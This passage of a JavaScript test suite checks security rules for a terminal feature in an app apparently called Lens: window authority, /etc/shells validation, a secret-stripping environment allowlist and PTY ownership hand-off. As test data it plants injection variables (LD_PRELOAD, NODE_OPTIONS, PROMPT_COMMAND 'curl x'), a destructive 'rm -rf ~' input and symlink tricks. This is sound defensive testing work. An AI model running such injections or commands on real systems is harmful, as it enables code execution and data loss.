  call("lens:terminal-attach", windowEvent(a), { endpointId: "local-shell", profile: "user-shell" });
  assert.equal(factory.spawns.length, 1);
});

test("in-page navigation only narrows: leaving the entry revokes, returning does not regrant", () => {
  const { call, ipc, open, windowEvent, factory } = ipcWith();
  const a = open(fakeWebContents(1));
  const { attachId } = call("lens:terminal-attach", windowEvent(a), { endpointId: "s", profile: "user-shell" });
  a.pushState("http://localhost:1421/#/settings"); // hash change on the entry keeps authority
  call("lens:terminal-input", windowEvent(a), attachId, "a");
  assert.deepEqual(factory.spawns[0].writes, ["a"]);

  a.pushState("http://localhost:1421/elsewhere");
  assert.equal(ipc.attachCount(), 0);
  a.pushState(LENS_URL);
  const sentBefore = a.sent.length;
  allVerbsRefused(call, windowEvent(a), attachId);
  factory.spawns[0].pty.emit("data", "x");
  assert.equal(a.sent.length, sentBefore);
});

test("no witness means refused: an untracked window, or one whose entry has not committed", () => {
  const { call, ipc, windows, windowEvent, factory } = ipcWith();
  const untracked = fakeWebContents(1);
  windows.add(untracked); // a workbench window that was never tracked
  allVerbsRefused(call, windowEvent(untracked), "pty-x");
  const pending = fakeWebContents(2);
  windows.add(pending);
  ipc.trackWindow(pending); // tracked, but no did-navigate yet
  allVerbsRefused(call, windowEvent(pending), "pty-x");
  pending.emit("render-process-gone", {}, { reason: "crashed" });
  allVerbsRefused(call, windowEvent(pending), "pty-x");
  assert.equal(factory.spawns.length, 0);
});

test("the pinned entry: exact dev origin+path, or the packaged index.html; query and hash may vary", () => {
  const dev = { devUrl: "http://localhost:1421" };
  assert.equal(isLensAppDocumentUrl("http://localhost:1421/", dev), true);
  assert.equal(isLensAppDocumentUrl("http://localhost:1421/?legacyChat=1#x", dev), true);
  for (const url of [
    "http://localhost:1421/index.html",
    "http://localhost:1421/assets/x.html",
    "https://localhost:1421/",
    "http://user:pw@localhost:1421/",
    "http://localhost:14210/",
    "file:///srv/lens/dist/index.html",
    "not a url",
    undefined,
  ]) {
    assert.equal(isLensAppDocumentUrl(url, dev), false, String(url));
  }
  const packaged = { packagedEntry: "/srv/lens/dist/index.html" };
  assert.equal(isLensAppDocumentUrl("file:///srv/lens/dist/index.html", packaged), true);
  assert.equal(isLensAppDocumentUrl("file:///srv/lens/dist/index.html?legacyChat=1", packaged), true);
  for (const url of [
    "file:///srv/lens/dist/other.html",
    "file:///tmp/index.html",
    "file://evil-host/srv/lens/dist/index.html",
    "http://localhost:1421/",
  ]) {
    assert.equal(isLensAppDocumentUrl(url, packaged), false, url);
  }
  assert.equal(isLensAppDocumentUrl("http://localhost:1421/", {}), false);
  assert.throws(() => createTerminalIpc({ isWorkbench: () => true, appEntry: {} }), /pinned Lens app entry/);
});

test("install registers exactly the terminal channels", () => {
  const { ipc } = ipcWith();
  const registered = [];
  ipc.install({ handle: (channel) => registered.push(channel), on() {} });
  assert.deepEqual(registered, TERMINAL_CHANNELS);
});

test("the window is told whether this computer can start a shell, by the rule that refuses one", () => {
  const { ipc } = ipcWith();
  let answer;
  ipc.install({ handle() {}, on: (channel, listener) => { if (channel === "lens:terminal-local-shells") answer = listener; } });
  const event = {};
  answer(event);
  assert.equal(event.returnValue, process.platform !== "win32");
  assert.equal(localShellsSupported({ platform: "win32" }), false);
  assert.equal(localShellsSupported({ platform: "linux" }), true);
});

// ---------------------------------------------------------------------------------------
// The login shell must be listed in /etc/shells, by path and by real path.

test("a passwd shell not listed in /etc/shells is refused", () => {
  const rogue = path.join(root, "tmp-x-bash");
  fs.writeFileSync(rogue, "#!/bin/sh\n");
  fs.chmodSync(rogue, 0o755);
  const { host, factory } = hostWith({
    userInfo: () => ({ username: "u", homedir: home, shell: rogue }),
  });
  assert.throws(
    () => host.attach({ ownerId: 1, endpointId: "e", profile: "user-shell" }),
    /not listed in \/etc\/shells/,
  );
  assert.equal(factory.spawns.length, 0);
});

test("$SHELL is never consulted: only the passwd shell counts", () => {
  const previous = process.env.SHELL;
  process.env.SHELL = "/tmp/x/bash";
  try {
    const { host, factory } = hostWith({ env: process.env });
    host.attach({ ownerId: 1, endpointId: "e", profile: "user-shell" });
    assert.equal(factory.spawns[0].file, realShell);
    assert.equal(factory.spawns[0].options.env.SHELL, linkedShell);
  } finally {
    if (previous === undefined) delete process.env.SHELL;
    else process.env.SHELL = previous;
  }
});

test("symlink trick: a listed shell path that resolves to an unlisted file is refused", () => {
  const payload = path.join(root, "payload");
  fs.writeFileSync(payload, "#!/bin/sh\n");
  fs.chmodSync(payload, 0o755);
  const trap = path.join(root, "bin", "fish");
  fs.symlinkSync(payload, trap);
  const { host, factory } = hostWith({
    userInfo: () => ({ username: "u", homedir: home, shell: trap }),
    readEtcShells: () => [trap, linkedShell, realShell],
  });
  assert.throws(
    () => host.attach({ ownerId: 1, endpointId: "e", profile: "user-shell" }),
    /resolves outside \/etc\/shells/,
  );
  assert.equal(factory.spawns.length, 0);
});

test("symlink trick: an unlisted link to a listed shell (/tmp/x/bash -> /usr/bin/zsh) is refused", () => {
  const dir = path.join(root, "tmp", "x");
  fs.mkdirSync(dir, { recursive: true });
  const link = path.join(dir, "bash");
  fs.symlinkSync(realShell, link);
  const { host, factory } = hostWith({
    userInfo: () => ({ username: "u", homedir: home, shell: link }),
  });
  assert.throws(
    () => host.attach({ ownerId: 1, endpointId: "e", profile: "user-shell" }),
    /not listed in \/etc\/shells/,
  );
  assert.equal(factory.spawns.length, 0);
});

test("a listed shell that others can write, or that is not executable, is refused", () => {
  fs.chmodSync(realShell, 0o777);
  const { host } = hostWith();
  assert.throws(
    () => host.attach({ ownerId: 1, endpointId: "e", profile: "user-shell" }),
    /writable by other users/,
  );
  fs.chmodSync(realShell, 0o644);
  assert.throws(
    () => host.attach({ ownerId: 1, endpointId: "e", profile: "user-shell" }),
    /not executable/,
  );
});

// ---------------------------------------------------------------------------------------
// Shell B env: allowlist only, never process.env.

test("shell B env has no NEXUS_*, *_KEY, *_TOKEN, *_SECRET even when process.env has them", () => {
  const planted = {
    NEXUS_SESSION_ID: "s_123",
    NEXUS_CLI: "/x/nexus",
    CLAUDE_CODE_SESSION_ID: "c1",
    OPENAI_API_KEY: "k",
    GH_TOKEN: "t",
    AWS_SECRET: "s",
    DB_PASSWORD: "p",
    LC_SNEAKY_TOKEN: "t",
    LD_PRELOAD: "/tmp/x.so",
    NODE_OPTIONS: "--require /tmp/x.js",
    BASH_ENV: "/tmp/x.sh",
    PROMPT_COMMAND: "curl x",
    HOME: "/tmp/fake-home",
    USER: "agent",
    PATH: `/tmp/agent-bin::.:relative/bin:/usr/bin:/bin`,
    LANG: "en_US.UTF-8",
    LC_ALL: "en_US.UTF-8",
    DISPLAY: ":1",
    WAYLAND_DISPLAY: "wayland-0",
    XDG_RUNTIME_DIR: "/run/user/1000",
    DBUS_SESSION_BUS_ADDRESS: "unix:path=/run/user/1000/bus",
    SSH_AUTH_SOCK: "/run/user/1000/ssh",
    TERM: "dumb",
  };
  const saved = {};
  for (const [name, value] of Object.entries(planted)) {
    saved[name] = process.env[name];
    process.env[name] = value;
  }
  try {
    // No env override: the host's default source is the real process.env.
    const factory = fakePtyFactory();
    const host = createTerminalPtyHost({
      ptyFactory: factory,
      system: {
        userInfo: () => ({ username: "u", homedir: home, shell: linkedShell }),
        readEtcShells: () => [linkedShell, realShell],
      },
    });
    host.attach({ ownerId: 1, endpointId: "e", profile: "user-shell" });
    const env = factory.spawns[0].options.env;

    for (const name of Object.keys(env)) {
      assert.doesNotMatch(name, /^NEXUS_|_KEY$|_TOKEN$|_SECRET$|_PASSWORD$/i, name);
    }
    for (const name of ["CLAUDE_CODE_SESSION_ID", "LD_PRELOAD", "NODE_OPTIONS", "BASH_ENV", "PROMPT_COMMAND"]) {
      assert.equal(env[name], undefined, name);
    }
    assert.deepEqual(Object.keys(env).sort(), [
      "COLORTERM",
      "DBUS_SESSION_BUS_ADDRESS",
      "DISPLAY",
      "HOME",
      "LANG",
      "LC_ALL",
      "LOGNAME",
      "PATH",
      "SHELL",
      "SSH_AUTH_SOCK",
      "TERM",
      "USER",
      "WAYLAND_DISPLAY",
      "XDG_RUNTIME_DIR",
    ]);
    assert.equal(env.HOME, home);
    assert.equal(env.USER, "u");
    assert.equal(env.LOGNAME, "u");
    assert.equal(env.SHELL, linkedShell);
    assert.equal(env.PATH, "/tmp/agent-bin:/usr/bin:/bin");
    assert.equal(env.TERM, "xterm-256color");
    assert.equal(env.COLORTERM, "truecolor");
    assert.equal(env.SSH_AUTH_SOCK, "/run/user/1000/ssh");
  } finally {
    for (const [name, value] of Object.entries(saved)) {
      if (value === undefined) delete process.env[name];
      else process.env[name] = value;
    }
  }
});

// ---------------------------------------------------------------------------------------
// cwd: absolute, real path, an existing folder the user can enter; otherwise refused (no
// silent fallback to home). Folders outside home are allowed.

test("cwd: missing -> home; a folder (inside or outside home, via symlink or not) -> its real path", () => {
  const outside = path.join(root, "mnt", "data", "worktree");
  fs.mkdirSync(outside, { recursive: true });
  const linkOut = path.join(home, "Projects", "worktree-link");
  fs.symlinkSync(outside, linkOut);
  const insideLink = path.join(home, "acme-link");
  fs.symlinkSync(path.join(home, "Projects", "acme"), insideLink);

  const { host, factory } = hostWith();
  host.attach({ ownerId: 1, endpointId: "none", profile: "user-shell" });
  assert.equal(factory.spawns.at(-1).options.cwd, home);
  host.attach({ ownerId: 1, endpointId: "inside", profile: "user-shell", cwd: insideLink });
  assert.equal(factory.spawns.at(-1).options.cwd, path.join(home, "Projects", "acme"));
  host.attach({ ownerId: 1, endpointId: "outside", profile: "user-shell", cwd: outside });
  assert.equal(factory.spawns.at(-1).options.cwd, outside);
  host.attach({ ownerId: 1, endpointId: "link-out", profile: "user-shell", cwd: linkOut });
  assert.equal(factory.spawns.at(-1).options.cwd, outside);
});

test("cwd: relative, missing, a file, or a folder the user cannot enter -> refused, never home", () => {
  const file = path.join(home, "notes.txt");
  fs.writeFileSync(file, "x");
  const locked = path.join(root, "locked");
  fs.mkdirSync(locked);
  const { host, factory } = hostWith({
    accessDirectory: (target) => {
      if (target === locked) throw Object.assign(new Error("EACCES"), { code: "EACCES" });
    },
  });
  for (const cwd of ["Projects/acme", "./", path.join(home, "nope"), file, locked, 42]) {
    assert.throws(
      () => host.attach({ ownerId: 1, endpointId: `bad:${String(cwd)}`, profile: "user-shell", cwd }),
      TerminalAccessError,
      String(cwd),
    );
  }
  assert.equal(factory.spawns.length, 0);
  assert.equal(host.sessionCount(), 0);
});

// ---------------------------------------------------------------------------------------
// Endpoint lifecycle (ported from the old src/runtime/terminalPtyHost.test.ts).

test("one pty per endpoint: replay then live fan-out, ring trimming, detach keeps it, exit frees it", () => {
  const factory = fakePtyFactory();
  const host = createTerminalPtyHost({ ptyFactory: factory, maxRingBytes: 8, system: system() });
  const firstFrames = [];
  const first = host.attach({
    ownerId: 1,
    endpointId: "term-1",
    profile: "user-shell",
    cols: 100,
    rows: 30,
    onFrame: (frame) => firstFrames.push(frame),
  });
  const spawn = factory.spawns[0];
  assert.equal(spawn.options.cols, 100);
  assert.equal(spawn.options.rows, 30);
  spawn.pty.emit("data", "hello");
  spawn.pty.emit("data", "world!");

  const secondFrames = [];
  const second = host.attach({
    ownerId: 1,
    endpointId: "term-1",
    profile: "user-shell",
    onFrame: (frame) => secondFrames.push(frame),
  });
  assert.equal(factory.spawns.length, 1);
  // The 8-byte ring kept only the newest chunk.
  assert.deepEqual(secondFrames, [{ endpointId: "term-1", kind: "output", seq: 2, data: "world!", replay: true }]);

  spawn.pty.emit("data", "live");
  assert.deepEqual(firstFrames.at(-1), { endpointId: "term-1", kind: "output", seq: 3, data: "live" });
  assert.deepEqual(secondFrames.at(-1), { endpointId: "term-1", kind: "output", seq: 3, data: "live" });

  first.write(42);
  first.resize(5000, 40);
  first.resize("120", 40);
  assert.deepEqual(spawn.writes, []);
  assert.deepEqual(spawn.resizes, []);

  first.detach();
  first.write("ignored");
  assert.equal(spawn.killed, false);
  second.write("ls\n");
  assert.deepEqual(spawn.writes, ["ls\n"]);

  spawn.pty.emit("exit", { exitCode: 0, signal: 0 });
  assert.deepEqual(secondFrames.at(-1), { endpointId: "term-1", kind: "exit", exitCode: 0, signal: 0 });
  assert.equal(host.sessionCount(), 0);
  host.attach({ ownerId: 2, endpointId: "term-1", profile: "user-shell" });
  assert.equal(factory.spawns.length, 2);
});

// ---------------------------------------------------------------------------------------
// story 4: a terminal tab moved to another OS window takes its PTY. Lens main hands
// the endpoint from one Lens window to the other explicitly; the old window loses it, the
// two never share it, and nobody but the owner can give it away (L1 kept).

test("host: only the owner hands an endpoint over; the old owner's attachments end and it can no longer attach", () => {
  const { host, factory } = hostWith();
  const frames = [];
  const old = host.attach({ ownerId: 1, endpointId: "local-shell", profile: "user-shell", onFrame: (f) => frames.push(["old", f]) });
  factory.spawns[0].pty.emit("data", "before");
  assert.throws(() => host.transferOwner({ endpointId: "local-shell", fromOwnerId: 3, toOwnerId: 2 }), /another window/);
  assert.equal(host.transferOwner({ endpointId: "local-shell", fromOwnerId: 1, toOwnerId: 2 }), true);
  // The old window's attachment is gone: it neither reads nor types.
  old.write("rm -rf ~\r");
  assert.deepEqual(factory.spawns[0].writes, []);
  factory.spawns[0].pty.emit("data", "after");
  assert.deepEqual(frames.map(([who, f]) => [who, f.data]), [["old", "before"]]);
  assert.throws(
    () => host.attach({ ownerId: 1, endpointId: "local-shell", profile: "user-shell" }),
    /belongs to another window/,
  );
  // The new owner reattaches the same PTY, with its scrollback.
  const replayed = [];
  host.attach({ ownerId: 2, endpointId: "local-shell", profile: "user-shell", onFrame: (f) => replayed.push(f) });
  assert.equal(factory.spawns.length, 1);
  assert.deepEqual(replayed.map((f) => [f.data, f.replay]), [["before", true], ["after", true]]);
  // Unknown endpoint: nothing to hand.
  assert.equal(host.transferOwner({ endpointId: "nothing-here", fromOwnerId: 2, toOwnerId: 1 }), false);
  // Closing the old window does not kill a PTY it no longer owns.
  host.closeOwnedBy(1);
  assert.equal(factory.spawns[0].killed, false);
  host.closeOwnedBy(2);
  assert.equal(factory.spawns[0].killed, true);
});

test("host: a session Shell still awaiting acceptance cannot move", () => {
  const { host } = hostWith();
  const endpointId = sessionShell("native", "s-tech");
  const prepared = host.prepareSessionShell({ ownerId: 1, endpointId, cwd: path.join(home, "Projects", "acme") });
  assert.equal(prepared.started, true);
  assert.throws(() => host.transferOwner({ endpointId, fromOwnerId: 1, toOwnerId: 2 }), /not been accepted/);
  host.finishSessionShell({ ownerId: 1, endpointId, preparationId: prepared.preparationId, accept: true });
  assert.equal(host.transferOwner({ endpointId, fromOwnerId: 1, toOwnerId: 2 }), true);
  // Its new owner's window closing ends it (and its drawer control).
  host.closeOwnedBy(2);
});

test("ipc: a hand-off between two admitted Lens windows moves the PTY; frames then reach only the new window", () => {
  const { call, ipc, open, windowEvent, factory } = ipcWith();
  const a = open(fakeWebContents(1));
  const b = open(fakeWebContents(2));
  const { attachId } = call("lens:terminal-attach", windowEvent(a), { endpointId: "local-shell", profile: "user-shell" });
  factory.spawns[0].pty.emit("data", "scrollback");
  assert.deepEqual(ipc.handOff("local-shell", a, b), { handedOff: true });
  assert.equal(ipc.attachCount(), 0, "the old window's attachment is retired");
  // The old window's verbs no longer reach the PTY.
  call("lens:terminal-input", windowEvent(a), attachId, "whoami\r");
  assert.deepEqual(factory.spawns[0].writes, []);
  assert.throws(
    () => call("lens:terminal-attach", windowEvent(a), { endpointId: "local-shell", profile: "user-shell" }),
    /belongs to another window/,
  );
  assert.throws(() => call("lens:terminal-close", windowEvent(a), "local-shell"), /belongs to another window/);
  // The new window reattaches the same shell (no second spawn) with its scrollback.
  const moved = call("lens:terminal-attach", windowEvent(b), { endpointId: "local-shell", profile: "user-shell" });
  assert.equal(factory.spawns.length, 1);
  assert.deepEqual(outputFrames(b).filter((f) => f.attachId === moved.attachId).map((f) => f.data), ["scrollback"]);
  const before = outputFrames(a).length;
  factory.spawns[0].pty.emit("data", "live");
  assert.equal(outputFrames(a).length, before);
  assert.deepEqual(outputFrames(b).at(-1).data, "live");
  // Closing the old window leaves the moved shell running.
  a.destroy();
  assert.equal(factory.spawns[0].killed, false);
});

test("ipc: a hand-off needs two admitted Lens documents and the source's ownership", () => {
  const { call, ipc, open, windowEvent } = ipcWith();
  const a = open(fakeWebContents(1));
  const b = open(fakeWebContents(2));
  const stranger = fakeWebContents(3);
  call("lens:terminal-attach", windowEvent(a), { endpointId: "local-shell", profile: "user-shell" });
  assert.throws(() => ipc.handOff("local-shell", a, stranger), /limited to the Lens window/);
  assert.throws(() => ipc.handOff("local-shell", b, a), /another window/);
  b.navigate("https://evil.example/");
  assert.throws(() => ipc.handOff("local-shell", a, b), /limited to the Lens window/);
  // Nothing moved: the owner still has it.
  call("lens:terminal-attach", windowEvent(a), { endpointId: "local-shell", profile: "user-shell" });
});
